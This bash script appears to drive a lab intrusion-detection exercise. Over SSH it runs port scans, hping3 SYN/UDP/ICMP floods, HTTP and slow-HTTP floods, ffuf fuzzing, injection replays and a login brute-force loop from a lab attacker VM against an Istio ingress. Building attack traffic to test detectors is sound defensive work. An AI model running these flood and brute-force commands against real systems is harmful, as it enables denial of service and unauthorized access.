#!/usr/bin/env bash
# Phase-2 Step C (driver): launch L3/4 + L7 attacks from the clab attacker VM (10.10.0.50) at the
# cluster's Istio ingress on the gateway node, over the clab LAN with the attacker's KNOWN IP.
# Same attack catalogue as 09_attack_from_vm.sh, retargeted and run over SSH (no minikube).
#
#   ./attack_from_clab.sh --all                 # one round of every attack (bounded-safe)
#   ./attack_from_clab.sh --only port_scan,injection
#   ./attack_from_clab.sh --l34                 # just the L3/4 set ; --l7 just the L7 set
#   ./attack_from_clab.sh --dur 30 --gap 20 --all
#
# Watch the detector (./capture_and_detect.sh) in another terminal to see the windows light up.
# SAFETY: your own clab lab only; bounded rates by default (--intense unlocks full force).
set -uo pipefail
HERE="$(cd "$(dirname "$0")" && pwd)"
export KUBECONFIG="${KUBECONFIG:-$HERE/clab-kubeconfig.yaml}"

ATK_IP=10.10.0.50; ATK_USER=ubuntu
GW_IP=10.10.0.10            # gateway node = where the Istio ingress NodePort is reachable
DUR=30; GAP=20; INTENSE=0; ONLY=""; SET=all
SSH_OPTS=(-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR)

while [[ $# -gt 0 ]]; do
    case "$1" in
        --all) SET=all; shift ;;
        --l34) SET=l34; shift ;;
        --l7) SET=l7; shift ;;
        --only) ONLY="$2"; SET=only; shift 2 ;;
        --dur) DUR="$2"; shift 2 ;;
        --gap) GAP="$2"; shift 2 ;;
        --intense) INTENSE=1; shift ;;
        --atk-ip) ATK_IP="$2"; shift 2 ;;
        --gw-ip) GW_IP="$2"; shift 2 ;;
        -h|--help) sed -n '2,16p' "$0"; exit 0 ;;
        *) echo "unknown arg: $1" >&2; exit 2 ;;
    esac
done

# ingress NodePort for http (same lookup deploy_istio_app.sh prints)
NP="$(kubectl -n istio-system get svc istio-ingressgateway -o jsonpath='{.spec.ports[?(@.name=="http2")].nodePort}' 2>/dev/null || true)"
[[ -n "$NP" ]] || { echo "ERROR: could not read ingress NodePort (is the app deployed?)." >&2; exit 1; }
URL="http://$GW_IP:$NP"
echo "==> target ingress: $URL   attacker: $ATK_USER@$ATK_IP (known source IP $ATK_IP)"
ssh "${SSH_OPTS[@]}" "$ATK_USER@$ATK_IP" 'echo ok' >/dev/null 2>&1 || { echo "ERROR: cannot SSH to attacker $ATK_IP (agent loaded? VM up?)." >&2; exit 1; }

L34_ATTACKS="port_scan syn_flood udp_flood icmp_flood conn_flood"
L7_ATTACKS="http_flood fuzzing injection brute_force slow_http"
case "$SET" in
    all) LIST="$L34_ATTACKS $L7_ATTACKS" ;;
    l34) LIST="$L34_ATTACKS" ;;
    l7)  LIST="$L7_ATTACKS" ;;
    only) LIST="${ONLY//,/ }" ;;
esac

cmd_for() {  # echo the remote shell command for one attack
    local a="$1"
    case "$a" in
        port_scan)   if [[ $INTENSE == 1 ]]; then echo "sudo nmap -sS -Pn -T4 -p- $GW_IP";
                     else echo "sudo nmap -sT -Pn -T3 --max-rate 200 -p 1-1024,$NP $GW_IP"; fi ;;
        syn_flood)   if [[ $INTENSE == 1 ]]; then echo "sudo timeout -s INT $DUR hping3 -S -p $NP --flood $GW_IP";
                     else echo "sudo timeout -s INT $DUR hping3 -S -p $NP -i u2000 $GW_IP"; fi ;;
        udp_flood)   if [[ $INTENSE == 1 ]]; then echo "sudo timeout -s INT $DUR hping3 --udp -p 53 --flood $GW_IP";
                     else echo "sudo timeout -s INT $DUR hping3 --udp -p 53 -i u2000 $GW_IP"; fi ;;
        icmp_flood)  if [[ $INTENSE == 1 ]]; then echo "sudo timeout -s INT $DUR hping3 --icmp --flood $GW_IP";
                     else echo "sudo timeout -s INT $DUR hping3 --icmp -i u2000 $GW_IP"; fi ;;
        conn_flood)  if [[ $INTENSE == 1 ]]; then echo "sudo timeout -s INT $DUR hping3 -S -p $NP --flood $GW_IP";
                     else echo "sudo timeout -s INT $DUR hping3 -S -p $NP -i u5000 $GW_IP"; fi ;;
        http_flood)  if [[ $INTENSE == 1 ]]; then echo "wrk -t4 -c100 -d${DUR}s -H 'User-Agent: atk-http_flood' $URL/";
                     else echo "timeout -s INT $DUR sh -c 'while :; do curl -s -o /dev/null -A atk-http_flood $URL/; sleep 0.5; done'"; fi ;;
        slow_http)   echo "timeout -s INT $DUR slowhttptest -c 500 -H -i 10 -r 50 -u $URL/ -x 24 -p 3 || true" ;;
        fuzzing)     echo "ffuf -s -w /home/ubuntu/fuzz.txt -u $URL/FUZZ -H 'User-Agent: atk-fuzzing' -rate 200 -t 20 -maxtime $DUR || true" ;;
        injection)   echo "for i in \$(seq 1 25); do while read p; do curl -s -o /dev/null -A atk-injection -G --data-urlencode \"q=\$p\" \"$URL/search\"; done < /home/ubuntu/inj.txt; done" ;;
        brute_force) echo "timeout -s INT $DUR sh -c 'i=0; while [ \$i -lt 2000 ]; do curl -s -o /dev/null -A atk-brute_force \"$URL/?u=admin&p=x\$i\"; i=\$((i+1)); done'" ;;
        *) echo "echo skip-unknown-$a" ;;
    esac
}

for a in $LIST; do
    c="$(cmd_for "$a")"
    echo; echo "=== [$a] $(date -u +%H:%M:%SZ) ==="; echo "    $c"
    ssh "${SSH_OPTS[@]}" "$ATK_USER@$ATK_IP" "$c" 2>&1 | sed 's/^/    /' | tail -5 || true
    echo "    (gap ${GAP}s)"; sleep "$GAP"
done
echo; echo "done. Check the detector output / $HERE/../clab-run/fused_alerts.csv"
